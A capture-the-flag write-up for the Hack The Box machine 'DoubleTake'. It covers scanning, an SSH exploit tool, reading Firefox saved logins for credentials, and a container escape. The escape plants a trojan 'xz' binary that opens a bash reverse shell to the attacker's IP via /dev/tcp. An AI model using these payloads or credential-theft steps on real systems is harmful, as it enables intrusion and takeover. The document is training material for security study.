---
title: "Assessment Field Notes: DoubleTake (Hack The Box)"
published: true
description: "Independent penetration testing notes for DoubleTake (HTB) by AraizCorp, validating CVE-2026-123158 with SALTPHANTOM-SSH and escaping Docker via /deploy."
tags: cybersecurity, hackthebox, pentesting, infosec
series: "HackTheBox Enterprise Assessments"
cover_image: "https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/doubletake/images/step-06.png"
---

# Assessment Field Notes: DoubleTake (Hack The Box)

![Hack The Box](https://img.shields.io/badge/Platform-Hack%20The%20Box-green.png?style=for-the-badge&logo=hackthebox) ![Difficulty](https://img.shields.io/badge/Difficulty-Easy-brightgreen.png?style=for-the-badge) ![OS](https://img.shields.io/badge/OS-Linux-blue.png?style=for-the-badge)

Independent field notes from **AraizCorp Security Labs** covering **DoubleTake** (Hack The Box).

> **Associated Tooling:** [araizcorp/CVE-2026-123158-SALTPHANTOM-SSH](https://github.com/araizcorp/CVE-2026-123158-SALTPHANTOM-SSH) · [GitHub Writeup](https://github.com/araizcorp/araizcorp-writeups/tree/main/hackthebox/doubletake)

---

## 1. Service Discovery

```bash
nmap -sV -sC -p- 10.129.248.123
```

![Service discovery](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/doubletake/images/step-06.png)

Port `80/tcp` requires Basic Auth (`Zentara`), while `22/tcp` runs OpenSSH 10.6 on Alpine/musl.

---

## 2. Initial Access (`SALTPHANTOM-SSH`)

Validating `alpine` with `saltphantom_ssh.py` (`CVE-2026-123158`) yielded an interactive container shell:

```bash
python saltphantom_ssh.py 10.129.248.123 -p 22 -u alpine -i
```

![SALTPHANTOM-SSH foothold](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/doubletake/images/step-04.png)

---

## 3. Lateral Pivot (`bob`)

Inspecting `~/.mozilla/firefox/profiles.ini` revealed `zentara.default`:

```bash
cat ~/.mozilla/firefox/profiles.ini
```

![Firefox profiles.ini](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/doubletake/images/step-01.png)

Listing the profile directory showed `logins.json`:

```bash
ls -la ~/.mozilla/firefox/zentara.default
```

![Profile directory](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/doubletake/images/step-02.png)

Reading `logins.json` exposed Base64-encoded credentials:

```bash
cat /home/alpine/.mozilla/firefox/zentara.default/logins.json
```

![Recovered logins.json](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/doubletake/images/step-03.png)

Decoding the password (`bob:CorrectHorseBatteryStaple`) granted SSH access as `bob`:

```bash
echo "Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==" | base64 -d
ssh bob@10.129.248.123
```

![SSH access as bob](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/doubletake/images/step-05.png)

Reading `user.txt`:

```bash
cat user.txt
```

![User flag](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/doubletake/images/step-07.png)

---

## 4. Host Escape (`/deploy` → `root`)

Compile a static trojan `xz` binary:

```bash
cat > xz.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>
int main(int argc, char *argv[]) {
    mount("proc", "/proc", "proc", 0, NULL);
    chroot("/proc/1/root");
    chdir("/");
    execl("/bin/bash", "bash", "-c",
        "bash -i >& /dev/tcp/10.10.15.128/4444 0>&1", NULL);
    return 1;
}
EOF
gcc -static -o xz xz.c
```

![Static xz compilation](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/doubletake/images/step-09.png)

Package into `plant.tar`:

```bash
mkdir -p pkg/usr/bin
cp xz pkg/usr/bin/xz
cd pkg && tar cf ../plant.tar usr/bin/xz && cd ..
```

![Packaging plant.tar](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/doubletake/images/step-10.png)

Upload `plant.tar` with `workspace=/`:

```bash
curl -u bob:CorrectHorseBatteryStaple \
  -F 'archive=@plant.tar' \
  -F 'workspace=/' \
  http://10.129.248.123/deploy
```

![Uploading plant.tar](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/doubletake/images/step-11.png)

Trigger decompression with `trigger.tar.xz` (`CVE-2026-41567`):

```bash
echo x > t && tar cf - t | xz > trigger.tar.xz
curl -u bob:CorrectHorseBatteryStaple \
  -F 'archive=@trigger.tar.xz' \
  -F 'workspace=/workspace' \
  http://10.129.248.123/deploy
```

![Triggering decompression](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/doubletake/images/step-12.png)

Catch the host `root` reverse shell:

```bash
nc -lvnp 4444
```

![Host root callback](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/doubletake/images/step-13.png)

Verify `root.txt`:

```bash
cat /root/root.txt
```

![Root flag](https://raw.githubusercontent.com/araizcorp/araizcorp-writeups/main/hackthebox/doubletake/images/step-08.png)

---

## 5. Key Takeaways

- Enforce `PasswordAuthentication no` on SSH and patch `musl` / OpenSSH (`CVE-2026-123158`).
- Upgrade Docker Engine beyond `29.5.0` (`CVE-2026-41567`).
- Never ship browser profiles or cached credentials inside container images.
